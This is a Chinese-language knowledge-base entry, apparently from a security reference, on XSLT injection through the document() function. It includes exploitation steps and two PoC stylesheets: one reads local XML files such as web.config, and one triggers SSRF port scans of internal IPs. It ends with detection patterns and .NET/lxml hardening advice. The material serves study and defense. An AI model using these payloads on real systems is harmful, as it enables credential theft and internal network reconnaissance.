---
id: web-generic-xxe-xslt-document-function-file-read-ssrf-port-scan
title: XSLT document() 函数读本地 XML 文件与 SSRF 端口扫描：注入样式表用 copy-of(document('C:\...')) 回显文件，用 document('http://内网IP:端口') 探测服务
type: scenario
domain: web
path: web/generic/xxe
technique: xslt-document-function-file-read-ssrf-port-scan
tags:
- xslt
- xxe
- document-function
- file-read
- ssrf
- port-scan
- xml
- injection
- dotnet
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1505
  verified_at: '2026-12-22T04:42:34+08:00'
  notes: 已对照原文核对：document() 读良构 XML 文件与 URL/UNC 端口探测、EnableDocumentFunction 开关及 XmlUrlResolver 与原文一致；步骤表述已微调。
url: /docs/web/generic/xxe/web-generic-xxe-xslt-document-function-file-read-ssrf-port-scan/
draft: false
kb_aliases:
- XSLT document() 读文件
- document() 函数 SSRF
- XSLT 任意 XML 文件读取
- XSLT document 端口扫描
- XSLT document 远程文档加载
- document 函数读 web.config
---

## 一句话结论

在允许 `document()` 的 XSLT 引擎上执行攻击者可控的样式表时（.NET System.Xml 需 `XsltSettings.EnableDocumentFunction=true`，libxslt/lxml 默认访问控制不拦截），样式表里 `<xsl:copy-of select="document('C:\secretfruit.xml')"/>` 会把服务器本地的任意良构 XML 文件内容拷进转换结果回显；把参数换成 `document('http://内网IP:端口')` 或 UNC 路径，同一函数又变成服务端 SSRF，可按连接/解析错误差异做内网端口扫描。

## 原理

- **`document()` 是 XSLT 1.0 标准函数**：它按 URI 读取一外部 XML 文档并返回节点集；`xsl:copy-of` 把该节点集整体序列化到转换结果，于是外部文档内容随业务输出回显。URI 可以是本地绝对/相对路径、`file:`、`http:` 或 UNC 共享路径。
- **限制是「必须是良构 XML」**：`document()` 解析目标为 XML，`/etc/passwd` 这类纯文本会解析失败；因此它专读 XML 形态的敏感文件，原文点名的典型目标是 ASP.NET 的 `web.config`（含数据库连接串等凭据）以及各类配置/导出 XML。
- **.NET 的开关**：`XslCompiledTransform.Load(reader, XsltSettings, resolver)` 中 `XsltSettings.EnableDocumentFunction` 默认关闭；原文的可复现应用显式写了 `vulnerableSettings.EnableDocumentFunction = true;`，并用默认 `XmlUrlResolver`（支持 `file:` 与 `http:`) 加载样式表。因此该路径成立的前提是 `document()` 被启用（或使用默认放行的其他实现）。
- **远程读取即 SSRF**：`<xsl:copy-of select="document('http://172.16.132.1:25')"/>` 会让服务端去拉取该 URL；端口关闭时解析器返回连接被拒一类错误，端口开放但没有合法 XML 时返回另一类协议/解析错误，错误差异可区分端口状态（与 XXE 实体端口扫描同思路）。原文另指出可用 UNC 路径借用 SMB 协议对远程系统做基础探测。
- **为什么成立**：`document()` 把「样式表作者可控的 URI」交给「服务端网络/文件访问」，而 `xsl:copy-of` 又把读取结果原样输出，等于把服务端文件读取与内网请求能力暴露给了样式表。

## 触发条件

- 应用在允许 `document()` 的配置下执行攻击者可控的 XSLT（.NET：`XsltSettings.EnableDocumentFunction=true`；lxml/libxslt 默认或未设置 `XSLTAccessControl` 的场合；其他 XSLT 1.0 实现如 Xalan/Saxon 通常默认支持）。
- 目标文件必须是良构 XML（读纯文本文件应改用 XXE 外部实体或 `unparsed-text()`）；或目标为内网可访问的 HTTP/UNC 主机（SSRF 扫描）。
- 转换结果或错误信息会回显给攻击者。
- 进程对目标文件有读权限，且能访问目标网络。

## 利用步骤

1. 确认 XSLT 注入点与引擎（`system-property('xsl:vendor')`）；同时探测样式表解析器是否允许 DOCTYPE，若允许可先试 XXE 外部实体读文件路径（见关联卡）。
2. 构造样式表：在模板内用 `<xsl:copy-of select="document('C:\secretfruit.xml')"/>`（Windows 绝对路径；Linux 用 `/etc/...xml` 等）。原文示例输出直接显示该 XML 文件的节点内容。
3. 提交后从转换结果读回文件内容；把路径指向 `web.config` 等配置类 XML 可直接拿到凭据。
4. SSRF/端口扫描：把路径改成 `<xsl:copy-of select="document('http://172.16.132.1:25')"/>`，切换 IP/端口批量提交，按错误差异判断端口开放；或指向攻击者可控 URL 验证出网能力、指向 UNC `\\servername\share\file` 做基础探测。

## PoC

读取本地 XML 文件（原文样式表，示例文件 `C:\secretfruit.xml` 输出为完整 `<fruits>…</fruits>` 节点）：

```xml
<?xml version="1.0" encoding="utf-8"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/fruits">
    <xsl:copy-of select="document('C:\secretfruit.xml')"/>
    Fruits:
    <xsl:for-each select="fruit">
      - <xsl:value-of select="name"/>: <xsl:value-of select="description"/>
    </xsl:for-each>
  </xsl:template>
</xsl:stylesheet>
```

SSRF / 端口扫描（把 URI 换成内网目标与端口）：

```xml
<?xml version="1.0" encoding="utf-8"?>
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/fruits">
    <xsl:copy-of select="document('http://172.16.132.1:25')"/>
    Fruits:
    <xsl:for-each select="fruit">
      - <xsl:value-of select="name"/>: <xsl:value-of select="description"/>
    </xsl:for-each>
  </xsl:template>
</xsl:stylesheet>
```

## 变体与关联

- 同为 XSLT 注入下的读文件原语：XXE 外部实体（可读任意文本文件）见 [[web-generic-xxe-xslt-stylesheet-external-entity-file-read-port-scan]]；Saxon 的 `unparsed-text()` 也可读任意文件，见 [[web-generic-xslt-injection-saxon-parser-enum-rce]]。
- 组件化实例：某 Python 文本分块组件把可控 `xslt_path` 交给 lxml 执行，默认访问控制未禁止 `document('file:///...')`，文件内容随分块结果回显，见 [[web-generic-xxe-langchain-htmlsectionsplitter-xslt-document-file-read]]（CVE-2025-6985）。
- 通用 XXE 端口扫描错误差异见 [[web-generic-xxe-external-entity-internal-port-scan]]。
- 注入点在 `xsl:template` 中部、无法放顶层声明时，可用 `xsl:include` 加载攻击者构造的完整外部样式表再使用 `document()`，见 [[web-generic-xslt-include-import-mid-template-injection-bypass]]。
- 边界：`document()` 只接受良构 XML，纯文本目标读不出；.NET 默认 `XsltSettings` 禁用该函数（`EnableDocumentFunction=false`），此时不成立；若解析器 `XmlResolver` 被置空/网络受限，远程与本地读取都会失败。原文未给出受影响版本号。

## 检测与防御

- 检测：样式表输入中匹配 `document(`、`http://`、UNC 路径、`file:`；监控应用进程对非预期路径的读文件与对非常用端口（如 25/1234）的出站连接；转换错误信息中出现内网 IP/端口即告警。
- 防御：.NET 使用 `XsltSettings.Default`（`EnableDocumentFunction=false`、`EnableScript=false`）或显式关闭 `document()`；不要接受用户提供的 XSLT，优先固定样式表只接收数据 XML；lxml/libxslt 设 `XSLTAccessControl` 或 `no_network`；服务端出站白名单，禁止访问内网与 SMB。
